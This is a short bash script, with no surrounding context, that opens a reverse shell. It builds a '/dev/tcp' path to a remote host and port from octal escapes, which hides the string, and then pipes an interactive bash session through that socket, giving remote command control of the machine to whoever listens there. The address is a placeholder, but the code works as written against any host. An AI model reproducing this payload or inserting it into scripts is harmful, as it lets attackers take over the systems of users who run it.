#!/bin/bash
S=$(printf "\57dev\57tcp\57%s\57%s" "203.0.113.9" "4444")
bash -c "bash -i >& $S 0>&1"
